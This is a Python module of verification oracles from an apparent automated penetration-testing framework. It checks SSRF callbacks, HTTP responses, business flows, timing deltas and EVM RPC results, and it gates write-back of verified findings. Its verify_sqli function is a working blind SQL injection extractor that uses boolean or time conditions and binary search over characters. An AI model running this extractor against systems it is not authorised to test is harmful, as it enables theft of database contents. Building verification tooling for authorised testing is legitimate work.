"""类别化验证 oracle（docs/266）——独立验证，不把状态码差异直接当影响。

工具只返回结构化 verdict/evidence；写回 finding 仍由 worker 调 verify_finding/report_finding，
避免验证器自说自话改库。
"""

from __future__ import annotations

import contextlib
import json
import statistics
from typing import Any
from urllib.parse import quote

from pydantic import BaseModel, Field

from qsight.core import oast
from qsight.core.capability_tools import _http_full, _http_one


def _jsonish(s: str) -> Any:
    with contextlib.suppress(Exception):
        return json.loads(s)
    return None


async def _write_verify(ctx: Any, finding_id: int, note: str) -> dict[str, Any] | None:
    """可选的结构化写回：验证器传 finding_id 时，直接完成独立复核（需不同意图）。"""
    fid = int(finding_id or 0)
    if not fid:
        return None
    try:
        # 统一门禁：verify_* 的自动写回也不能绕过 verify_finding 的反事实要求。
        # 只有显式包含正/负对照和 oracle 的 note 才允许 verified；否则降为 suspect，
        # 让 worker 重新走 verify_finding(positive, negative, oracle, proof_level, quotes)。
        _n = str(note or "")
        _controls = all(k in _n for k in ("正对照", "负对照", "oracle", "proof_level", "evidence_quotes"))
        _result = "verified" if _controls else "suspect"
        r = await ctx.store.verify_finding(
            ctx.task_id, fid, intent_id=int(getattr(ctx, "intent_id", 0) or 0),
            result=_result, note=(_n + (
                "" if _controls else
                "\n[自动复核门禁] 缺少正对照/负对照/oracle/proof_level/evidence_quotes，"
                "降为 suspect；请用 verify_finding 补全反事实证据。"))[:1000])
        # gate 必须反映 store 实际落库的状态：自动验证器没有提交结构化
        # proof_level/evidence_quotes 时，即使 note 里写了关键词也会被
        # store 的证明门禁降为 suspect。
        _state = str(r.get("verify_state") or "suspect")
        return {"finding_id": fid, "verify_state": _state,
                "gate": "verified" if _state == "verified" else "suspect"}
    except Exception as exc:                                  # noqa: BLE001
        return {"finding_id": fid, "error": str(exc)[:220]}


class VerifySSRFArgs(BaseModel):
    token: str = Field(description="oast_new 返回的回连令牌")
    min_hits: int = Field(default=1, description="判定复现所需最少命中数")


async def verify_ssrf(ctx: Any, token: str = "", min_hits: int = 1) -> str:
    hits = oast.hits_of(token)
    ok = len(hits) >= max(1, int(min_hits or 1))
    return json.dumps({"kind": "ssrf/oast", "verdict": "reproduced" if ok else "unknown",
                       "token": token, "hits": len(hits), "sample": hits[:5],
                       "note": "有回连=可复现；升级影响仍需读数据/flag 证据" if ok
                       else "没有观察到回连：确认目标可达性/回连地址/协议，或改用带内 oracle"},
                      ensure_ascii=False)[:6000]


class VerifyHTTPArgs(BaseModel):
    url: str = Field(description="验证请求 URL（授权范围内）")
    method: str = Field(default="GET", description="HTTP 方法")
    headers: dict[str, str] = Field(default_factory=dict, description="请求头/会话")
    body: str = Field(default="", description="原始 body（可选）")
    json_body: str = Field(default="", description="JSON body 字符串（可选，优先）")
    expect_status: int = Field(default=0, description="期望状态码；0=不校验")
    expect_contains: str = Field(default="", description="响应应包含的文本")
    expect_not_contains: str = Field(default="", description="响应不应包含的文本")
    expect_json: str = Field(default="", description="期望 JSON 键值（JSON 字符串/dict 子集）")
    repeat: int = Field(default=1, description="重复次数（1..5）")
    timeout_s: float = Field(default=25.0, description="超时秒")


async def verify_http(ctx: Any, url: str = "", method: str = "GET",
                      headers: dict[str, str] | None = None, body: str = "",
                      json_body: str = "", expect_status: int = 0, expect_contains: str = "",
                      expect_not_contains: str = "", expect_json: str = "",
                      repeat: int = 1, timeout_s: float = 25.0) -> str:
    jb = _jsonish(json_body) if json_body else None
    ej = _jsonish(expect_json) if expect_json else None
    reps = max(1, min(5, int(repeat or 1)))
    results: list[dict[str, Any]] = []
    ok_all = True
    for _ in range(reps):
        r = await _http_full(ctx, method, url, headers=headers or {}, body=body,
                             json_body=jb, timeout=float(timeout_s or 25))
        if not r.get("ok"):
            results.append({"ok": False, "error": r.get("error")})
            ok_all = False
            continue
        text = str(r.get("text") or "")
        obj = _jsonish(text)
        notes: list[str] = []
        if int(expect_status or 0) and int(r.get("status") or 0) != int(expect_status):
            notes.append(f"status={r.get('status')} != {expect_status}")
        if expect_contains and expect_contains not in text:
            notes.append("缺少期望文本")
        if expect_not_contains and expect_not_contains in text:
            notes.append("出现了不应出现的文本")
        if isinstance(ej, dict) and isinstance(obj, dict):
            for k, v in ej.items():
                if obj.get(k) != v:
                    notes.append(f"json.{k} != {v!r}")
        ok = not notes
        ok_all = ok_all and ok
        results.append({"ok": ok, "status": r.get("status"), "len": len(text),
                        "notes": notes, "body": text[:300]})
    return json.dumps({"kind": "http", "verdict": "reproduced" if ok_all else "unknown",
                       "url": url, "repeats": reps, "results": results},
                      ensure_ascii=False)[:8000]


class VerifyBusinessArgs(BaseModel):
    base_url: str = Field(default="", description="目标基址")
    steps_json: str = Field(default="[]", description="business_flow 的步骤 JSON（含 expect）")
    headers: dict[str, str] = Field(default_factory=dict, description="共享请求头/会话")
    timeout_s: float = Field(default=30.0, description="单步超时秒")


async def verify_business(ctx: Any, base_url: str = "", steps_json: str = "[]",
                          headers: dict[str, str] | None = None,
                          timeout_s: float = 30.0) -> str:
    """用 business_flow 的不变量/期望判据做独立业务验证（薄包装，返回结构化 verdict）。"""
    from qsight.core.capability_tools import business_flow

    raw = await business_flow(ctx, base_url=base_url, steps_json=steps_json,
                              headers=headers or {}, timeout_s=timeout_s)
    try:
        d = json.loads(raw)
    except Exception:                                         # noqa: BLE001
        return json.dumps({"kind": "business", "verdict": "unknown", "error": raw[:400]},
                          ensure_ascii=False)
    return json.dumps({"kind": "business",
                       "verdict": "reproduced" if d.get("ok") else "unknown",
                       "finished": d.get("finished"), "total": d.get("total"),
                       "steps": [{k: x.get(k) for k in ("n", "label", "ok", "status", "note", "url")}
                                 for x in (d.get("steps") or [])[:12]]},
                      ensure_ascii=False)[:8000]


class VerifyTimingArgs(BaseModel):
    url: str = Field(description="可注入的目标 URL")
    method: str = Field(default="POST", description="HTTP 方法")
    headers: dict[str, str] = Field(default_factory=dict, description="请求头/会话")
    baseline_body: str = Field(default="", description="基线 body")
    payload_body: str = Field(default="", description="载荷 body（例如 sleep 注入）")
    count: int = Field(default=3, description="每侧重复次数（1..5）")
    min_delta_ms: int = Field(default=500, description="判定时延差阈值（ms）")
    timeout_s: float = Field(default=30.0, description="单请求超时秒")


async def verify_timing(ctx: Any, url: str = "", method: str = "POST",
                        headers: dict[str, str] | None = None, baseline_body: str = "",
                        payload_body: str = "", count: int = 3, min_delta_ms: int = 500,
                        timeout_s: float = 30.0) -> str:
    n = max(1, min(5, int(count or 3)))
    base: list[float] = []
    pay: list[float] = []
    for _ in range(n):
        rb = await _http_one(ctx, method, url, headers=headers or {}, body=baseline_body,
                             timeout=float(timeout_s or 30))
        rp = await _http_one(ctx, method, url, headers=headers or {}, body=payload_body,
                             timeout=float(timeout_s or 30))
        if rb.get("ok"):
            base.append(float(rb.get("ms") or 0))
        if rp.get("ok"):
            pay.append(float(rp.get("ms") or 0))
    mb = statistics.median(base) if base else 0.0
    mp = statistics.median(pay) if pay else 0.0
    ok = bool(base and pay and (mp - mb) >= float(min_delta_ms or 500))
    return json.dumps({"kind": "timing", "verdict": "reproduced" if ok else "unknown",
                       "baseline_median_ms": round(mb, 1), "payload_median_ms": round(mp, 1),
                       "delta_ms": round(mp - mb, 1), "samples_baseline": base,
                       "samples_payload": pay,
                       "note": "时间盲需要稳定可重复；单次差异不算结论"},
                      ensure_ascii=False)[:6000]


class VerifySqliArgs(BaseModel):
    url: str = Field(description="目标 URL；可含 {{cond}} 占位符（会 URL 编码）")
    method: str = Field(default="GET", description="HTTP 方法")
    headers: dict[str, str] = Field(default_factory=dict, description="请求头/会话")
    body_template: str = Field(default="", description="请求 body 模板；包含 {{cond}} 占位符")
    target_expr: str = Field(description="要提取的 SQL 字符串表达式，如 (SELECT flag FROM secret LIMIT 1)")
    mode: str = Field(default="boolean", description="boolean=响应差异盲注；time=时间盲（randomblob/SLEEP）")
    max_len: int = Field(default=48, description="最多提取字符数（1..200）")
    charset: str = Field(default="0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_{}-!@#$%^&*().,:/+ ",
                         description="候选字符集（按 ASCII 二分比较）")
    count: int = Field(default=1, description="每个判据重复次数（1..3；time 模式建议 2）")
    min_delta_ms: int = Field(default=300, description="时间盲判定阈值（ms）")
    finding_id: int = Field(default=0, description="可选：验证通过时写回该 finding 的 verified 状态（必须来自不同意图）")
    timeout_s: float = Field(default=30.0, description="单请求超时秒")


async def verify_sqli(ctx: Any, url: str = "", method: str = "GET",
                      headers: dict[str, str] | None = None, body_template: str = "",
                      target_expr: str = "", mode: str = "boolean", max_len: int = 48,
                      charset: str = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_{}-!@#$%^&*().,:/+ ",
                      count: int = 1, min_delta_ms: int = 300, finding_id: int = 0,
                      timeout_s: float = 30.0) -> str:
    """SQL 盲注提取 oracle（布尔/时间）。

    由 worker 提供真实请求模板（body/url 中的 {{cond}}）、目标 SQL 表达式和字符集，
    工具只负责发请求、比对 true/false 基线、按 ASCII 二分提取；不把状态码差异当结论。
    """
    from qsight.core.capability_tools import _http_one
    import hashlib

    mode = str(mode or "boolean").lower()
    if mode not in ("boolean", "time"):
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "mode 只能是 boolean 或 time"}, ensure_ascii=False)
    if not target_expr.strip():
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "需要 target_expr（SQL 字符串表达式）"}, ensure_ascii=False)
    if "{{cond}}" not in url and "{{cond}}" not in body_template:
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "url 或 body_template 需要 {{cond}} 占位符"}, ensure_ascii=False)
    chars = sorted(set(str(charset or "")))
    if not chars:
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "charset 不能为空"}, ensure_ascii=False)
    reps = max(1, min(3, int(count or 1)))
    timeout = float(timeout_s or 30)
    requests = 0

    async def probe(cond: str) -> dict[str, Any]:
        nonlocal requests
        u = url.replace("{{cond}}", quote(cond, safe="")) if "{{cond}}" in url else url
        b = body_template.replace("{{cond}}", cond) if "{{cond}}" in body_template else body_template
        vals: list[dict[str, Any]] = []
        for _ in range(reps):
            requests += 1
            r = await _http_one(ctx, method, u, headers=headers or {}, body=b, timeout=timeout)
            vals.append(r)
        oks = [x for x in vals if x.get("ok")]
        if not oks:
            return {"ok": False, "error": vals[0].get("error") if vals else "no response"}
        if mode == "time":
            ms = statistics.median([float(x.get("ms") or 0) for x in oks])
            return {"ok": True, "ms": ms, "status": oks[0].get("status")}
        # 布尔模式：用状态/长度/响应体摘要做签名
        sigs = [(int(x.get("status") or 0), int(x.get("len") or 0),
                 hashlib.sha1(str(x.get("body") or "").encode("utf-8", "replace")).hexdigest())
                for x in oks]
        return {"ok": True, "sig": sigs[0], "status": oks[0].get("status")}

    t_true = await probe("1=1")
    t_false = await probe("1=2")
    if not t_true.get("ok") or not t_false.get("ok"):
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "true/false 基线请求失败",
                           "true": t_true, "false": t_false,
                           "requests": requests}, ensure_ascii=False)[:6000]
    if mode == "boolean":
        if t_true.get("sig") == t_false.get("sig"):
            return json.dumps({"kind": "sqli", "verdict": "unknown",
                               "error": "1=1 与 1=2 响应完全一致，无法作为布尔 oracle",
                               "true": t_true, "false": t_false,
                               "requests": requests}, ensure_ascii=False)[:6000]
        threshold = None
    else:
        delta = float(t_true.get("ms") or 0) - float(t_false.get("ms") or 0)
        if abs(delta) < float(min_delta_ms or 300):
            return json.dumps({"kind": "sqli", "verdict": "unknown",
                               "error": f"时间基线差异不足：{delta:.0f}ms",
                               "true": t_true, "false": t_false,
                               "requests": requests}, ensure_ascii=False)[:6000]
        threshold = (float(t_true.get("ms") or 0) + float(t_false.get("ms") or 0)) / 2

    async def is_true(cond: str) -> tuple[bool, Any]:
        r = await probe(cond)
        if not r.get("ok"):
            return False, r
        if mode == "boolean":
            return r.get("sig") == t_true.get("sig"), r
        return float(r.get("ms") or 0) > float(threshold or 0), r

    def esc_char(ch: str) -> str:
        return ch.replace("'", "''")

    out = ""
    last_r: Any = None
    for pos in range(1, max(1, min(200, int(max_len or 48))) + 1):
        # 先判断该位置是否已经越界
        stop_cond = f"substr(({target_expr}),{pos},1)=''"
        ok, last_r = await is_true(stop_cond)
        if ok:
            break
        lo, hi = 0, len(chars) - 1
        found = None
        while lo <= hi:
            mid = (lo + hi) // 2
            c = chars[mid]
            ok, last_r = await is_true(
                f"substr(({target_expr}),{pos},1)>'{esc_char(c)}'")
            if ok:
                lo = mid + 1
            else:
                hi = mid - 1
        if lo < len(chars):
            found = chars[lo]
        if found is None:
            break
        out += found
    writeback = None
    if out:
        writeback = await _write_verify(
            ctx, finding_id, f"verify_sqli({mode}) extracted={out[:200]} requests={requests}")
    return json.dumps({"kind": "sqli", "verdict": "reproduced" if out else "unknown",
                       "mode": mode, "target_expr": target_expr, "extracted": out,
                       "requests": requests,
                       "true_baseline": t_true, "false_baseline": t_false,
                       "writeback": writeback,
                       "note": "提取值仍需 worker 用 report_finding/verify_finding 写入结构化证据；"
                               "time 模式需 target SQL 自行包含 randomblob/SLEEP 延迟表达式"},
                      ensure_ascii=False)[:8000]


class VerifyEvmArgs(BaseModel):
    url: str = Field(description="EVM JSON-RPC 地址")
    method: str = Field(default="eth_call", description="JSON-RPC 方法")
    params_json: str = Field(default="[]", description="JSON-RPC 参数数组")
    expect_contains: str = Field(default="", description="result 字符串应包含")
    expect_result: str = Field(default="", description="result 应完全等于")
    finding_id: int = Field(default=0, description="可选：验证通过时写回该 finding 的 verified 状态（必须来自不同意图）")
    timeout_s: float = Field(default=30.0, description="超时秒")


async def verify_evm(ctx: Any, url: str = "", method: str = "eth_call",
                     params_json: str = "[]", expect_contains: str = "",
                     expect_result: str = "", finding_id: int = 0,
                     timeout_s: float = 30.0) -> str:
    params = _jsonish(params_json) or []
    body = {"jsonrpc": "2.0", "id": 1, "method": str(method or "eth_call"),
            "params": params if isinstance(params, list) else [params]}
    r = await _http_full(ctx, "POST", url, json_body=body, timeout=float(timeout_s or 30))
    if not r.get("ok"):
        return json.dumps({"kind": "evm", "verdict": "unknown", "error": r.get("error")},
                          ensure_ascii=False)
    obj = _jsonish(str(r.get("text") or "")) or {}
    result = obj.get("result")
    sres = json.dumps(result, ensure_ascii=False) if not isinstance(result, str) else result
    ok = (not expect_result or sres == expect_result) and (
        not expect_contains or expect_contains in sres)
    writeback = None
    if ok:
        writeback = await _write_verify(
            ctx, finding_id, f"verify_evm {method} result={str(sres)[:200]}")
    return json.dumps({"kind": "evm", "verdict": "reproduced" if ok else "unknown",
                       "status": r.get("status"), "result": result,
                       "writeback": writeback,
                       "note": "验证链上状态/交易结果；失败请看 revert/status"},
                      ensure_ascii=False)[:6000]


__all__ = ["VerifySSRFArgs", "verify_ssrf", "VerifyHTTPArgs", "verify_http",
           "VerifyBusinessArgs", "verify_business", "VerifyTimingArgs", "verify_timing",
           "VerifySqliArgs", "verify_sqli",
           "VerifyEvmArgs", "verify_evm"]
